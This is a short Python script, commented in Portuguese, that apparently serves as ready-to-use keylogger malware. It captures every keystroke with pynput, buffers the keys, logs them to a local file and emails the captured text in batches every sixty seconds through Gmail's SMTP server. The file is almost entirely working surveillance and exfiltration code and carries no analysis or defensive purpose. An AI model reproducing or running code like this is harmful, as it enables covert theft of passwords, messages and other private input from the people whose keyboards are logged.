"""
keylogger_exfil.py - Captura teclas e envia por e-mail em lotes.
Requer conta Gmail com verificação em 2 etapas + senha de app.
Ajuste SENHA_APP (ou use a variável de ambiente SENHA_APP).

Parar: tecla ESC  |  Envio automático a cada INTERVALO_ENVIO segundos.
"""

import os
import smtplib
import threading
import time
from email.message import EmailMessage
from pathlib import Path

from pynput import keyboard

DESTINO = "exemplo@gmail.com"
REMETENTE = "exemplo@gmail.com"          # troque se for enviar de outra conta
SENHA_APP = os.getenv("SENHA_APP", "COLE_AQUI_A_SENHA_DE_APP")
SMTP_HOST, SMTP_PORTA = "smtp.gmail.com", 465

LOG = Path("keylog.txt")
INTERVALO_ENVIO = 60          # segundos entre envios

_lock = threading.Lock()
_buffer: list[str] = []


def enviar_email(conteudo: str) -> None:
    msg = EmailMessage()
    msg["From"] = REMETENTE
    msg["To"] = DESTINO
    msg["Subject"] = f"Keylog - {time.strftime('%Y-%m-%d %H:%M:%S')}"
    msg.set_content(conteudo)

    try:
        with smtplib.SMTP_SSL(SMTP_HOST, SMTP_PORTA, timeout=30) as smtp:
            smtp.login(REMETENTE, SENHA_APP)
            smtp.send_message(msg)
        print(f"[+] Lote enviado ({len(conteudo)} chars)")
    except Exception as e:
        print(f"[-] Falha no envio: {e}")


def descarregar_buffer() -> str:
    with _lock:
        if not _buffer:
            return ""
        conteudo = "".join(_buffer)
        _buffer.clear()
    return conteudo


def enviar_pendente() -> None:
    conteudo = descarregar_buffer()
    if not conteudo:
        return
    with LOG.open("a", encoding="utf-8") as f:
        f.write(conteudo)
    enviar_email(conteudo)


def loop_envio() -> None:
    while True:
        time.sleep(INTERVALO_ENVIO)
        enviar_pendente()


def on_press(key) -> bool | None:
    try:
        tecla = key.char
    except AttributeError:
        tecla = f"[{key.name}]"

    with _lock:
        _buffer.append(tecla)

    if key == keyboard.Key.esc:
        enviar_pendente()
        print("[i] Encerrando.")
        return False
    return None


def main() -> None:
    print(f"[i] Capturando. Destino: {DESTINO} | ESC para parar.")
    threading.Thread(target=loop_envio, daemon=True).start()
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
    enviar_pendente()


if __name__ == "__main__":
    main()